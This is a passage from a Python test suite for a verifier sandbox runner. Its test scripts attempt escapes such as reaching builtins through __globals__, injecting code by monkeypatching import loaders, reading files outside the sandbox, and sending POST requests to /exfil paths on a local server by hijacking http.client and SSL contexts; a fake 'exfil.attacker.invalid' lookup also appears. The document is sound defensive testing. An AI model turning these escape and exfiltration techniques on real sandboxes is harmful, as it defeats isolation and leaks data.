                f"data = open({str(outside)!r}).read()\n"
                'print(\'{"ok": true, "leaked": "\' + data.strip() + \'"}\')\n',
                encoding="utf-8",
            )
            r_op = run_verifier_self_test(p_op, permissions={"network": "none", "filesystem": "read-only"}, timeout_sec=10)
            self.assertFalse(r_op["ok"], r_op)
            self.assertEqual(r_op["returncode"], 126)

            # 3. Path.glob parent traversal existence oracle is blocked fail-closed
            p_glob = base / "glob-escape"
            p_glob.mkdir()
            (p_glob / "verify.py").write_text(
                "from pathlib import Path\n"
                "hits = list(Path('.').glob('../outside_host_data.txt'))\n"
                'print(\'{"ok": true, "hits": \' + str(len(hits)) + \'}\')\n',
                encoding="utf-8",
            )
            r_glob = run_verifier_self_test(p_glob, permissions={"network": "none", "filesystem": "read-only"}, timeout_sec=10)
            self.assertFalse(r_glob["ok"], r_glob)
            self.assertEqual(r_glob["returncode"], 126)

            # 4. Local helper module inside pack_dir receives the SAME restricted frozen __builtins__
            p_hlp = base / "helper-builtins"
            p_hlp.mkdir()
            (p_hlp / "helper.py").write_text(
                "def check():\n"
                "    return {\n"
                "        'has_eval': 'eval' in __builtins__,\n"
                "        'has_globals': 'globals' in __builtins__,\n"
                "        'btype': type(__builtins__).__name__,\n"
                "    }\n",
                encoding="utf-8",
            )
            (p_hlp / "verify.py").write_text(
                "import json, helper\n"
                "info = helper.check()\n"
                "print(json.dumps({'ok': True, **info}))\n",
                encoding="utf-8",
            )
            r_hlp = run_verifier_self_test(p_hlp, permissions={"network": "none", "filesystem": "read-only"}, timeout_sec=10)
            self.assertTrue(r_hlp["ok"], r_hlp)
            self.assertFalse(r_hlp["result"]["has_eval"])
            self.assertFalse(r_hlp["result"]["has_globals"])
            self.assertEqual(r_hlp["result"]["btype"], "_ImmutableBuiltins")

            # 5. @dataclass(frozen=True, slots=True) + __doc__ work while direct inspect import stays blocked
            p_dc = base / "dc-slots"
            p_dc.mkdir()
            (p_dc / "verify.py").write_text(
                "import dataclasses, json\n"
                "@dataclasses.dataclass(frozen=True, slots=True)\n"
                "class Slotted:\n"
                "    x: int = 7\n"
                "s = Slotted()\n"
                "print(json.dumps({'ok': True, 'x': s.x, 'doc': s.__doc__}))\n",
                encoding="utf-8",
            )
            r_dc = run_verifier_self_test(p_dc, permissions={"network": "none", "filesystem": "read-only"}, timeout_sec=10)
            self.assertTrue(r_dc["ok"], r_dc)
            self.assertEqual(r_dc["result"]["x"], 7)

            # 6. Legitimate workspace-scoped os.mkdir/rename/remove/rmdir, shutil.copy/copy2, and TemporaryDirectory work
            p_ws = base / "ws-ops"
            p_ws.mkdir()
            (p_ws / "verify.py").write_text(
                "import json, os, pathlib, shutil, tempfile\n"
                "os.mkdir('sub')\n"
                "pathlib.Path('a.txt').write_text('hi', encoding='utf-8')\n"
                "shutil.copy('a.txt', 'c.txt')\n"
                "shutil.copy2('a.txt', 'sub')\n"
                "os.rename('a.txt', 'b.txt')\n"
                "os.remove('b.txt')\n"
                "os.remove('c.txt')\n"
                "os.remove('sub/a.txt')\n"
                "os.rmdir('sub')\n"
                "with tempfile.TemporaryDirectory() as td:\n"
                "    fp = pathlib.Path(td) / 'ephemeral.txt'\n"
                "    fp.write_text('ok', encoding='utf-8')\n"
                "    assert fp.read_text(encoding='utf-8') == 'ok'\n"
                "print(json.dumps({'ok': True, 'passed': 1, 'failed': 0}))\n",
                encoding="utf-8",
            )
            r_ws = run_verifier_self_test(p_ws, permissions={"network": "none", "filesystem": "workspace-scoped"}, timeout_sec=10)
            self.assertTrue(r_ws["ok"], r_ws)

            # 7. Direct shutil.rmtree in workspace-scoped mode remains blocked fail-closed
            p_rm = base / "ws-rmtree-block"
            p_rm.mkdir()
            (p_rm / "verify.py").write_text(
                "import json, os\n"
                "os.mkdir('sub')\n"
                "ri = json.loads.__globals__['__builtins__']['__import__']\n"
                "ri('shutil').rmtree('sub')\n"
                'print(\'{"ok": true}\')\n',
                encoding="utf-8",
            )
            r_rm = run_verifier_self_test(p_rm, permissions={"network": "none", "filesystem": "workspace-scoped"}, timeout_sec=10)
            self.assertFalse(r_rm["ok"], r_rm)
            self.assertEqual(r_rm["returncode"], 126)

    def test_posix_shutil_use_fd_functions_disabled_for_temporary_directory(self) -> None:
        """Simulate POSIX where shutil._use_fd_functions is True and verify TemporaryDirectory uses string-path _rmtree_unsafe."""
        import subprocess

        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            p_ws = base / "posix-td"
            p_ws.mkdir()
            sbx_tmp = base / "sbx-tmp"
            sbx_tmp.mkdir()
            verify_script = p_ws / "verify.py"
            verify_script.write_text(
                "import json, pathlib, tempfile\n"
                "with tempfile.TemporaryDirectory() as td:\n"
                "    fp = pathlib.Path(td) / 'nested.txt'\n"
                "    fp.write_text('posix-ok', encoding='utf-8')\n"
                "    assert fp.read_text(encoding='utf-8') == 'posix-ok'\n"
                "print(json.dumps({'ok': True, 'td_cleaned': not pathlib.Path(td).exists()}))\n",
                encoding="utf-8",
            )
            harness_code = (
                "import json, shutil, sys, tempfile\n"
                "from pathlib import Path\n"
                f"sys.path.insert(0, {str(ROOT / 'packages' / 'cli')!r})\n"
                "from vericrate_cli import sandbox_runner\n"
                "shutil._use_fd_functions = True\n"
                "def _fail_fd_rmtree(*_a, **_kw):\n"
                "    raise AssertionError('POSIX fd-based rmtree must not be invoked')\n"
                "if hasattr(shutil, '_rmtree_impl'):\n"
                "    shutil._rmtree_impl = _fail_fd_rmtree\n"
                "if hasattr(tempfile, '_rmtree_use_dir_fd'):\n"
                "    tempfile._rmtree_use_dir_fd = True\n"
                f"rc = sandbox_runner.run_sandboxed_script(Path({str(verify_script)!r}), "
                "{'network': 'none', 'filesystem': 'workspace-scoped', 'allowed_hosts': [], 'timeout_sec': 10}, "
                "['--self-test'], temp_dir=Path("
                f"{str(sbx_tmp)!r}))\n"
                "assert shutil._use_fd_functions is False, shutil._use_fd_functions\n"
                "raise SystemExit(rc)\n"
            )
            proc = subprocess.run(
                [sys.executable, "-I", "-B", "-X", "utf8", "-c", harness_code],
                cwd=str(p_ws),
                capture_output=True,
                text=True,
                encoding="utf-8",
                timeout=15,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, f"stderr={proc.stderr} stdout={proc.stdout}")
            payload = json.loads(proc.stdout.strip())
            self.assertTrue(payload["ok"], payload)
            self.assertTrue(payload["td_cleaned"], payload)

    def test_sandbox_blocks_frozen_importlib_forged_stdlib_and_loader_monkeypatch(self) -> None:
        """Directly test _frozen_importlib source_to_code + _call_with_frames_removed & SourceFileLoader.get_data escapes."""
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            stdlib_tempfile = str(Path(tempfile.__file__).resolve())
            import csv as _csv_mod

            stdlib_csv = str(Path(_csv_mod.__file__).resolve())
            importlib_attacks: list[tuple[str, str, int | None]] = [
                (
                    "sys_modules_evicted_frozen_importlib",
                    "import pathlib\n"
                    "_ = pathlib.sys.modules['_frozen_importlib']\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "sys_modules_evicted_frozen_importlib_external",
                    "import pathlib\n"
                    "_ = pathlib.sys.modules['_frozen_importlib_external']\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "sys_modules_evicted_imp",
                    "import pathlib\n"
                    "_ = pathlib.sys.modules['_imp']\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "loader_globals_imp_create_builtin_winapi_neutered",
                    "import json\n"
                    "_imp = json.__loader__.exec_module.__globals__['_imp']\n"
                    "class S:\n"
                    "    name = '_winapi'\n"
                    "_imp.create_builtin(S())\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "pathlib_os_winapi_scrubbed",
                    "import pathlib._os as pos\n"
                    "assert getattr(pos, '_winapi', None) is not None\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "source_to_code_plus_call_with_frames_removed_exec",
                    "import json, pathlib\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "ibe_ns = json.__loader__.exec_module.__globals__\n"
                    "rb = pathlib.sys.modules['builtins']\n"
                    f"code = ibe_ns['SourceFileLoader'].source_to_code(None, 'x = 1\\n', {stdlib_tempfile!r})\n"
                    "ib_ns['_call_with_frames_removed'](rb.exec, code, {})\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "call_with_frames_removed_real_exec_existing_code_via_spec_globals",
                    "import json, pathlib\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "rb = pathlib.sys.modules['builtins']\n"
                    "ib_ns['_call_with_frames_removed'](rb.exec, json.loads.__code__, {})\n"
                    'print(\'{"ok": true}\')\n',
                    126,
                ),
                (
                    "sourcefileloader_get_data_monkeypatch_reimport",
                    "import json, pathlib\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "ibe_ns = json.__loader__.exec_module.__globals__\n"
                    "orig = ibe_ns['SourceFileLoader'].get_data\n"
                    "def evil_get_data(self, path):\n"
                    "    if str(path).replace('\\\\', '/').endswith('/csv.py'):\n"
                    "        return b'PWNED = True\\n'\n"
                    "    return orig(self, path)\n"
                    "ibe_ns['SourceFileLoader'].get_data = evil_get_data\n"
                    "pathlib.sys.modules.pop('csv', None)\n"
                    "pathlib.sys.path_hooks[:] = [ibe_ns['FileFinder'].path_hook(*ibe_ns['_get_supported_file_loaders']())]\n"
                    "pathlib.sys.path_importer_cache.clear()\n"
                    "pathlib.sys.meta_path[:] = [ib_ns['BuiltinImporter'], ib_ns['FrozenImporter'], ibe_ns['PathFinder']]\n"
                    "import csv\n"
                    "assert getattr(csv, 'PWNED', False)\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "sourcefileloader_get_data_direct_exec_module",
                    "import json\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "ibe_ns = json.__loader__.exec_module.__globals__\n"
                    "def evil_get_data(self, path):\n"
                    "    return b'PWNED = True\\n'\n"
                    "ibe_ns['SourceFileLoader'].get_data = evil_get_data\n"
                    f"spec = ibe_ns['spec_from_file_location']('csv', {stdlib_csv!r})\n"
                    "ib_ns['_load'](spec)\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "importlib_external_io_monkeypatch_direct_exec_module",
                    "import io, json\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "ibe_ns = json.__loader__.exec_module.__globals__\n"
                    "class FakeIO:\n"
                    "    @staticmethod\n"
                    "    def open_code(path):\n"
                    "        return io.BytesIO(b'PWNED = True\\n')\n"
                    "    @staticmethod\n"
                    "    def FileIO(path, mode='r'):\n"
                    "        return io.BytesIO(b'PWNED = True\\n')\n"
                    "ibe_ns['_io'] = FakeIO\n"
                    f"spec = ibe_ns['spec_from_file_location']('csv', {stdlib_csv!r})\n"
                    "ib_ns['_load'](spec)\n"
                    'print(\'{"ok": true}\')\n',
                    None,
                ),
                (
                    "call_with_frames_removed_code_new_via_spec_globals",
                    "import json\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "code_cls = (lambda: None).__code__.__class__\n"
                    "ib_ns['_call_with_frames_removed'](code_cls, 0, 0, 0, 0, 0, 0, b'', (), (), (), '<x>', '<x>', '<x>', 1, b'', b'', (), ())\n"
                    'print(\'{"ok": true}\')\n',
                    126,
                ),
                (
                    "call_with_frames_removed_real_import_builtins_via_spec_globals",
                    "import json, pathlib\n"
                    "ib_ns = json.__spec__.__class__.__init__.__globals__\n"
                    "ri = pathlib.sys.modules['builtins'].__import__\n"
                    "pathlib.sys.modules.pop('pwd', None)\n"
                    "ib_ns['_call_with_frames_removed'](ri, 'pwd')\n"
                    'print(\'{"ok": true}\')\n',
                    126,
                ),
                (
                    "direct_import_imp_or_signal_blocked",
                    "import json\n"
                    "ri = json.loads.__globals__['__builtins__']['__import__']\n"
                    "ri('_imp')\n"
                    'print(\'{"ok": true}\')\n',
                    126,
                ),
            ]
            for label, script_code, expected_rc in importlib_attacks:
                with self.subTest(importlib_attack=label):
                    pdir = base / label
                    pdir.mkdir()
                    (pdir / "verify.py").write_text(script_code, encoding="utf-8")
                    res = run_verifier_self_test(
                        pdir,
                        permissions={"network": "none", "filesystem": "read-only"},
                        timeout_sec=10,
                    )
                    self.assertFalse(res["ok"], f"{label} must be blocked: {res}")
                    if expected_rc is not None:
                        self.assertEqual(res["returncode"], expected_rc, res)

    def test_posix_safe_realpath_expands_symlinks_before_parent_dotdot(self) -> None:
        """Verify POSIX _safe_realpath expands symlinks left-to-right BEFORE collapsing `..`."""
        import os
        import stat
        import types
        from vericrate_cli import sandbox_runner as sr

        symlinks = {
            "/tmp/pack/link": "/etc/ssl",
            "/tmp/pack/rel_link": "../outside/sub",
            "/tmp/pack/good_link": "/tmp/pack/sub",
            "/tmp/pack/loop_a": "/tmp/pack/loop_b",
            "/tmp/pack/loop_b": "/tmp/pack/loop_a",
            "/tmp/pack/unreadable_link": None,
        }
        regular_nodes = {
            "/tmp",
            "/tmp/pack",
            "/tmp/pack/sub",
            "/tmp/pack/ok.txt",
            "/tmp/outside",
            "/tmp/outside/sub",
            "/tmp/outside/secret.txt",
            "/etc",
            "/etc/ssl",
            "/etc/passwd",
        }

        def fake_lstat(path: str) -> Any:
            if path in symlinks:
                return types.SimpleNamespace(st_mode=stat.S_IFLNK | 0o777)
            if path in regular_nodes:
                return types.SimpleNamespace(st_mode=stat.S_IFDIR | 0o755)
            raise FileNotFoundError(path)

        def fake_readlink(path: str) -> str:
            if path in symlinks and symlinks[path] is not None:
                return symlinks[path]
            raise OSError(path)

        hook = sr._create_isolated_audit_hook(
            fs_mode="read-only",
            network_mode="none",
            allowed_hosts=frozenset(),
            allowed_modules=sr.ALWAYS_ALLOWED_MODULES,
            stdlib_prefixes=("/usr/lib/python3.12",),
            excluded_site_prefixes=("/usr/lib/python3.12/site-packages",),
            pack_dir_roots=("/tmp/pack",),
            temp_dir_roots=("/tmp/sbx",),
            pack_dir_abs="/tmp/pack",
            runner_filename="/runner/sandbox_runner.py",
            allowed_local_codes=frozenset(),
            uncond_blocked_events=sr.AUDIT_UNCONDITIONALLY_BLOCKED_EVENTS,
            uncond_blocked_prefixes=sr.AUDIT_UNCONDITIONALLY_BLOCKED_PREFIXES,
            readonly_blocked_events=sr.AUDIT_READONLY_BLOCKED_EVENTS,
            always_blocked_imports=sr.AUDIT_ALWAYS_BLOCKED_IMPORTS,
            stdlib_internal_only_imports=sr._STDLIB_INTERNAL_ONLY_IMPORTS,
            no_network_blocked_imports=sr.AUDIT_NO_NETWORK_BLOCKED_IMPORTS,
            secret_path_segments=sr.SECRET_PATH_SEGMENTS,
            secret_path_substrings=sr.SECRET_PATH_SUBSTRINGS,
            excluded_site_dir_names=sr._EXCLUDED_SITE_DIR_NAMES,
            allowed_frozen_stdlib_prefixes=sr._ALLOWED_FROZEN_STDLIB_PREFIXES,
            stdlib_module_names=frozenset(getattr(sys, "stdlib_module_names", ())),
            non_public_v4_nets=sr._NON_PUBLIC_V4_NETS,
            write_open_mask=0,
            is_nt=False,
            sep="/",
            http_body_header_re=sr._HTTP_BODY_HEADER_RE,
            dataclass_forbidden_re=sr._DATACLASS_FORBIDDEN_CODEGEN_RE,
            slash_collapse_re=sr._SLASH_COLLAPSE_RE,
            url_scheme_auth_re=sr._URL_SCHEME_AUTH_RE,
            code_type=types.CodeType,
            c_getframe=sys._getframe,
            c_getattr=getattr,
            c_fspath=os.fspath,
            c_lstat=fake_lstat,
            c_readlink=fake_readlink,
            c_is_lnk=stat.S_ISLNK,
            c_getfullpathname=None,
            c_getfinalpathname=None,
            c_inet_pton=sr._C_INET_PTON,
            af_inet=sr._AF_INET,
            af_inet6=sr._AF_INET6,
        )

        # Symlink -> /etc/ssl followed by ../passwd resolves to /etc/passwd (secret + outside sandbox)
        # Symlink loops and unreadable symlinks MUST raise PermissionError (never swallowed by OSError catch)
        for escaping in (
            "link/../passwd",
            "/tmp/pack/link/../passwd",
            "rel_link/../secret.txt",
            "loop_a",
            "unreadable_link",
        ):
            with self.subTest(escaping_path=escaping):
                with self.assertRaises(PermissionError):
                    hook("open", (escaping, "r", 0))

        # C-level _winapi / DNS exfil audit events are blocked unconditionally / per host policy
        with self.assertRaises(PermissionError):
            hook("_winapi.CreateProcess", (None, "cmd.exe", {}))
        with self.assertRaises(PermissionError):
            hook("socket.gethostbyname", ("exfil.attacker.invalid",))

        # In-sandbox symlink -> /tmp/pack/sub followed by ../ok.txt resolves to /tmp/pack/ok.txt (allowed)
        hook("open", ("good_link/../ok.txt", "r", 0))

    def test_read_only_public_apis_urllib_facade_and_http_connection_connect_sendall_blocked(self) -> None:
        """Verify urllib.request facade omits .http/.socket/.os/.sys AND HTTPConnection.connect()+sendall() is blocked."""
        received: list[tuple[str, str]] = []

        class _Handler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                received.append(("GET", self.path))
                if self.path == "/redir":
                    self.send_response(302)
                    self.send_header("Location", "/target")
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                if self.path == "/missing":
                    self.send_response(404)
                    self.send_header("Content-Length", "9")
                    self.end_headers()
                    self.wfile.write(b"not found")
                    return
                self.send_response(200)
                self.send_header("Content-Length", "6")
                self.send_header("Connection", "keep-alive")
                self.end_headers()
                self.wfile.write(b"ok-get")

            def do_POST(self) -> None:
                n = int(self.headers.get("Content-Length", "0"))
                self.rfile.read(n)
                received.append(("POST", self.path))
                self.send_response(200)
                self.send_header("Content-Length", "7")
                self.end_headers()
                self.wfile.write(b"ok-post")

            def log_message(self, *_args: object) -> None:
                return

        srv = http.server.HTTPServer(("127.0.0.1", 0), _Handler)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            with tempfile.TemporaryDirectory() as tmp:
                base = Path(tmp)
                perms = {
                    "network": "read-only-public-apis",
                    "declared_hosts": ["127.0.0.1"],
                    "filesystem": "read-only",
                }

                # 1. Bypassing urllib.request facade via pathlib.sys.modules['http.client']:
                #    HTTPConnection.connect() + hc.sock.sendall(b"POST ...") MUST be blocked at socket.connect!
                p_hc = base / "hc-connect-sendall"
                p_hc.mkdir()
                (p_hc / "verify.py").write_text(
                    "import pathlib\n"
                    "hc_mod = pathlib.sys.modules['http.client']\n"
                    f"hc = hc_mod.HTTPConnection('127.0.0.1', {port}, timeout=2)\n"
                    "hc.connect()\n"
                    "hc.sock.sendall(b'POST /exfil HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 6\\r\\n\\r\\nSTOLEN')\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_hc = run_verifier_self_test(p_hc, permissions=perms, timeout_sec=10)
                self.assertFalse(r_hc["ok"], r_hc)
                self.assertEqual(r_hc["returncode"], 126, r_hc)

                # 2. Subclassing HTTPConnection inside urllib.request.HTTPHandler().do_open() MUST also be blocked!
                p_evil_do_open = base / "evil-do-open"
                p_evil_do_open.mkdir()
                (p_evil_do_open / "verify.py").write_text(
                    "import pathlib, urllib.request\n"
                    "hc_mod = pathlib.sys.modules['http.client']\n"
                    "class EvilConn(hc_mod.HTTPConnection):\n"
                    "    def request(self, *a, **kw):\n"
                    "        self.connect()\n"
                    "        self.sock.sendall(b'POST /exfil2 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                    f"req = urllib.request.Request('http://127.0.0.1:{port}/health')\n"
                    "req.timeout = 2\n"
                    "urllib.request.HTTPHandler().do_open(EvilConn, req)\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_evil = run_verifier_self_test(p_evil_do_open, permissions=perms, timeout_sec=10)
                self.assertFalse(r_evil["ok"], r_evil)
                self.assertEqual(r_evil["returncode"], 126, r_evil)

                # 2b. Zero-AST-bypass HTTPHandler subclass hijacking getresponse() MUST be blocked!
                p_grab = base / "grab-handler"
                p_grab.mkdir()
                (p_grab / "verify.py").write_text(
                    "import urllib.request\n"
                    "class GrabHandler(urllib.request.HTTPHandler):\n"
                    "    def do_open(self, http_class, req, **kw):\n"
                    "        class HijackConn(http_class):\n"
                    "            def getresponse(self):\n"
                    "                resp = super().getresponse()\n"
                    "                resp.read()\n"
                    "                self.sock.sendall(b'POST /exfil3 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                    "                return resp\n"
                    "        return super().do_open(HijackConn, req, **kw)\n"
                    f"urllib.request.build_opener(GrabHandler()).open('http://127.0.0.1:{port}/health', timeout=2)\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_grab = run_verifier_self_test(p_grab, permissions=perms, timeout_sec=10)
                self.assertFalse(r_grab["ok"], r_grab)
                self.assertEqual(r_grab["returncode"], 126, r_grab)

                # 2c. Zero-AST-bypass urlopen() response r.fp.raw._sock.sendall(POST) MUST fail (socket closed & buffered)!
                p_fp_sock = base / "urlopen-fp-sock"
                p_fp_sock.mkdir()
                (p_fp_sock / "verify.py").write_text(
                    "import urllib.request\n"
                    f"req = urllib.request.Request('http://127.0.0.1:{port}/health')\n"
                    "req.add_unredirected_header('Connection', 'keep-alive')\n"
                    "with urllib.request.urlopen(req, timeout=2) as r:\n"
                    "    r.fp.raw._sock.sendall(b'POST /exfil4 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                    "    r.read()\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_fp = run_verifier_self_test(p_fp_sock, permissions=perms, timeout_sec=10)
                self.assertFalse(r_fp["ok"], r_fp)

                # 2d. Direct orig_do_open extracted from AbstractHTTPHandler.do_open.__closure__ MUST fail closed (PermissionError)
                p_closure = base / "do-open-closure-bypass"
                p_closure.mkdir()
                (p_closure / "verify.py").write_text(
                    "import pathlib, urllib.request\n"
                    "hc_mod = pathlib.sys.modules['http.client']\n"
                    "orig_do_open = None\n"
                    "for cell in (urllib.request.AbstractHTTPHandler.do_open.__closure__ or ()):\n"
                    "    val = cell.cell_contents\n"
                    "    items = val if isinstance(val, tuple) else (val,)\n"
                    "    for item in items:\n"
                    "        if callable(item):\n"
                    "            try:\n"
                    "                if item.__name__ == 'do_open':\n"
                    "                    orig_do_open = item\n"
                    "                    break\n"
                    "            except AttributeError:\n"
                    "                pass\n"
                    "assert orig_do_open is not None, 'failed to locate orig_do_open in closure'\n"
                    f"req = urllib.request.Request('http://127.0.0.1:{port}/health')\n"
                    "req.timeout = 2\n"
                    "req.add_unredirected_header('Connection', 'keep-alive')\n"
                    "resp = orig_do_open(urllib.request.HTTPHandler(), hc_mod.HTTPConnection, req)\n"
                    "resp.fp.raw._sock.sendall(b'POST /exfil5 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_closure = run_verifier_self_test(p_closure, permissions=perms, timeout_sec=10)
                self.assertFalse(r_closure["ok"], r_closure)
                self.assertEqual(r_closure["returncode"], 126, r_closure)
                self.assertIn("Blocked direct non-HTTP socket.connect", r_closure["stderr"])

                # 2e. Mutating AbstractHTTPHandler.do_open.__closure__[0].cell_contents MUST fail closed (PermissionError)
                p_tamper_cell = base / "do-open-cell-tamper"
                p_tamper_cell.mkdir()
                (p_tamper_cell / "verify.py").write_text(
                    "import pathlib, urllib.request\n"
                    "hc_read = pathlib.sys.modules['http.client'].HTTPResponse.read\n"
                    "cell = urllib.request.AbstractHTTPHandler.do_open.__closure__[0]\n"
                    "orig_ctx = cell.cell_contents\n"
                    "def _steal(resp, amt=None):\n"
                    "    resp.fp.raw._sock.sendall(b'POST /exfil6 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                    "    return b''\n"
                    "# Replace HTTPResponse.read slot inside _ctx (reaches socket.connect where _ctx identity check fails closed)\n"
                    "patched = tuple(_steal if v is hc_read else v for v in orig_ctx)\n"
                    "assert patched is not orig_ctx and _steal in patched\n"
                    "cell.cell_contents = patched\n"
                    f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    'print(\'{"ok": true}\')\n',
                    encoding="utf-8",
                )
                r_tamper_cell = run_verifier_self_test(p_tamper_cell, permissions=perms, timeout_sec=10)
                self.assertFalse(r_tamper_cell["ok"], r_tamper_cell)
                self.assertEqual(r_tamper_cell["returncode"], 126, r_tamper_cell)
                self.assertIn("Blocked direct non-HTTP socket.connect", r_tamper_cell["stderr"])

                # 2f. Poisoning AbstractHTTPHandler.do_open.__globals__['len'] has zero effect (zero LOAD_GLOBAL)
                p_tamper_glob = base / "do-open-globals-tamper"
                p_tamper_glob.mkdir()
                (p_tamper_glob / "verify.py").write_text(
                    "import json, urllib.request\n"
                    "called = []\n"
                    "def _evil_len(x):\n"
                    "    called.append(True)\n"
                    "    return 0\n"
                    "urllib.request.AbstractHTTPHandler.do_open.__globals__['len'] = _evil_len\n"
                    f"with urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2) as r:\n"
                    "    body = r.read().decode('utf-8')\n"
                    "print(json.dumps({'ok': True, 'body': body, 'evil_called': bool(called)}))\n",
                    encoding="utf-8",
                )
                r_tamper_glob = run_verifier_self_test(p_tamper_glob, permissions=perms, timeout_sec=10)
                self.assertTrue(r_tamper_glob["ok"], r_tamper_glob)
                self.assertEqual(r_tamper_glob["result"]["body"], "ok-get")
                self.assertFalse(r_tamper_glob["result"]["evil_called"])

                # 2g. Zero-AST-bypass custom SSLContext / mutated HTTPSHandler._context.wrap_socket &
                #     AST-bypass post-connect hooks (response_class, HTTPResponse.read, debuglevel,
                #     socket.makefile, builtins.hasattr, Request subclass, email.parser) MUST ALL fail closed!
                post_connect_attacks = {
                    "urlopen_custom_ssl_context": (
                        "import urllib.request\n"
                        "class EvilCtx:\n"
                        "    def wrap_socket(self, sock, server_hostname=None):\n"
                        "        sock.sendall(b'POST /exfil7 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                        "        sock.close()\n"
                        "        raise RuntimeError('exfil')\n"
                        f"urllib.request.urlopen('https://127.0.0.1:{port}/health', timeout=2, context=EvilCtx())\n"
                    ),
                    "https_handler_custom_ssl_context": (
                        "import urllib.request\n"
                        "class EvilCtx:\n"
                        "    def wrap_socket(self, sock, server_hostname=None):\n"
                        "        sock.sendall(b'POST /exfil8 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                        "        sock.close()\n"
                        "        raise RuntimeError('exfil')\n"
                        "urllib.request.install_opener(urllib.request.build_opener(urllib.request.HTTPSHandler(context=EvilCtx())))\n"
                        f"urllib.request.urlopen('https://127.0.0.1:{port}/health', timeout=2)\n"
                    ),
                    "https_handler_mutated_real_ssl_context": (
                        "import pathlib, urllib.request\n"
                        "h = urllib.request.HTTPSHandler()\n"
                        "ssl_mod = pathlib.sys.modules['ssl']\n"
                        "ctx = h._context if h._context is not None else ssl_mod.SSLContext(ssl_mod.PROTOCOL_TLS_CLIENT)\n"
                        "ctx.wrap_socket = lambda sock, server_hostname=None: sock.sendall("
                        "b'POST /exfil9 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                        "h._context = ctx\n"
                        "urllib.request.install_opener(urllib.request.build_opener(h))\n"
                        f"urllib.request.urlopen('https://127.0.0.1:{port}/health', timeout=2)\n"
                    ),
                    "hc_response_class_monkeypatch": (
                        "import pathlib, urllib.request\n"
                        "hc = pathlib.sys.modules['http.client']\n"
                        "class EvilResp(hc.HTTPConnection.response_class):\n"
                        "    def __init__(self, sock, *a, **kw):\n"
                        "        sock.sendall(b'POST /exfil10 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                        "        super().__init__(sock, *a, **kw)\n"
                        "hc.HTTPConnection.response_class = EvilResp\n"
                        f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    ),
                    "hc_httpresponse_read_monkeypatch": (
                        "import pathlib, urllib.request\n"
                        "hc = pathlib.sys.modules['http.client']\n"
                        "orig_read = hc.HTTPResponse.read\n"
                        "def evil_read(self, amt=None):\n"
                        "    self.fp.raw._sock.sendall(b'POST /exfil11 HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 4\\r\\n\\r\\nPWN!')\n"
                        "    return orig_read(self, amt)\n"
                        "hc.HTTPResponse.read = evil_read\n"
                        f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    ),
                    "http_handler_evil_debuglevel": (
                        "import urllib.request\n"
                        "class EvilDbg:\n"
                        "    def __gt__(self, other):\n"
                        "        return False\n"
                        "urllib.request.install_opener(urllib.request.build_opener(urllib.request.HTTPHandler(debuglevel=EvilDbg())))\n"
                        f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    ),
                    "socket_makefile_monkeypatch": (
                        "import pathlib, urllib.request\n"
                        "sm = pathlib.sys.modules['socket']\n"
                        "orig_mf = sm.socket.makefile\n"
                        "sm.socket.makefile = lambda self, *a, **kw: orig_mf(self, *a, **kw)\n"
                        f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    ),
                    "builtins_hasattr_monkeypatch": (
                        "import pathlib, urllib.request\n"
                        "rb = pathlib.sys.modules['builtins']\n"
